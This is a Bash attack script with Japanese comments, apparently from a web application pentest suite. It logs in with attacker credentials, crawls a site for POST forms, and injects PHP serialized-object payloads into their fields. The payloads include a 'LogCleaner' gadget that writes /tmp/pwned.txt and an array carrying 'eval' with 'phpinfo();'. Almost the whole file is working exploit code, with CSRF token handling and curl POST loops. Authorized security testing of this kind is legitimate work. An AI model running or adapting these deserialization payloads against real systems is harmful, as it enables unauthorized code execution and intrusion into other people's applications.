#!/bin/bash
# 安全でないデシリアライゼーション
# クロールで発見したPOSTフォームのフィールドにシリアライズペイロードを送信

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないデシリアライゼーション ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてPOSTフォームを発見
log "Step1: サイトをクロールしてPOSTフォームを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

POST_ENDPOINTS=()
log "Step2: POSTフォームとそのフィールドを収集..."
while IFS= read -r path; do
    BODY=$(get "$path")
    # ページには他にもフォーム（ナビのログアウトフォーム等）があるため、
    # parse_forms でフォーム単位に正しく分離する（action・fieldsとも同じフォームのものを使う）。
    while IFS="$PARSE_FORMS_IFS" read -r action method has_file file_field fields; do
        [ "$method" != "POST" ] && continue
        action=$(echo "$action" | strip_origin)
        field_list=$(echo "$fields" | tr ',' '\n' | grep -v '^_token$' | grep -v '^_method$')
        ok "POSTフォーム発見: $path → action=$action fields=[$(echo "$field_list" | tr '\n' ' ')]"
        # form_data / data / payload / content 系のフィールドがあるものを優先
        if echo "$field_list" | grep -qiE "form_data|payload|data|content|body|value"; then
            ok "  → シリアライズ候補フィールドあり"
            fields_csv=$(echo "$field_list" | tr '\n' ',' | sed 's/,$//')
            [ -n "$action" ] && POST_ENDPOINTS+=("$action|$path|$fields_csv") || POST_ENDPOINTS+=("$path|$path|$fields_csv")
        fi
    done < <(echo "$BODY" | parse_forms)
    sleep 0.1
done < <(head -50 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# クロールで見つからなければワークフロー申請をフォールバックで試す
if [ ${#POST_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。ワークフロー申請エンドポイントを試行..."
    TEMPLATES_BODY=$(get "/workflow/templates")
    TEMPLATE_ID=$(echo "$TEMPLATES_BODY" | grep -oP '/workflow/applications/create/\K\d+' | head -1)
    if [ -n "$TEMPLATE_ID" ]; then
        ok "テンプレートID: $TEMPLATE_ID"
        POST_ENDPOINTS+=("/workflow/applications|/workflow/applications/create/$TEMPLATE_ID")
    else
        warn "テンプレートなし"
    fi
fi
sleep_delay

# シリアライズペイロード
PAYLOADS=(
    'O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:15:"/tmp/pwned.txt";s:6:"action";s:6:"rotate";}'
    'a:2:{s:4:"type";s:4:"eval";s:4:"data";s:10:"phpinfo();";}'
    'O:8:"stdClass":1:{s:4:"test";s:4:"data";}'
)

# Step3: 発見したフォームの各フィールドにペイロードを送信
for entry in $(printf '%s\n' "${POST_ENDPOINTS[@]}" | sort -u | head -5); do
    POST_ACTION=$(echo "$entry" | cut -d'|' -f1)
    FORM_PAGE=$(echo "$entry" | cut -d'|' -f2)
    FIELDS_CSV=$(echo "$entry" | cut -d'|' -f3)
    log "対象: $POST_ACTION (フォームページ: $FORM_PAGE)"

    BODY=$(get "$FORM_PAGE")
    CSRF=$(echo "$BODY" | grep -oP 'name="_token" value="\K[^"]+' | head -1)
    [ -z "$CSRF" ] && CSRF=$(get_csrf "/dashboard")

    # Step2でフォーム単位に確認済みのフィールド名をそのまま使う
    ALL_FIELDS=$(echo "$FIELDS_CSV" | tr ',' '\n')
    ok "フィールド: $(echo "$ALL_FIELDS" | tr '\n' ' ')"

    # 通常のリクエストをまず送信（ベースライン）
    NORMAL_DATA="_token=$CSRF"
    for field in $ALL_FIELDS; do
        NORMAL_DATA="${NORMAL_DATA}&${field}=normal_value"
    done
    NORMAL_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$POST_ACTION" \
        -d "$NORMAL_DATA")
    ok "通常リクエスト: HTTP $NORMAL_STATUS"
    sleep_delay

    # 各フィールドにシリアライズペイロードを送信
    for field in $ALL_FIELDS; do
        for payload in "${PAYLOADS[@]}"; do
            CSRF=$(get_csrf "$FORM_PAGE")
            STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
                -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
                -X POST "$BASE_URL$POST_ACTION" \
                -d "_token=$CSRF" \
                --data-urlencode "${field}=${payload}")
            ok "payload → ${field}: HTTP $STATUS"
            sleep 0.3
        done
    done
    sleep_delay
done

log "デシリアライゼーション攻撃完了"
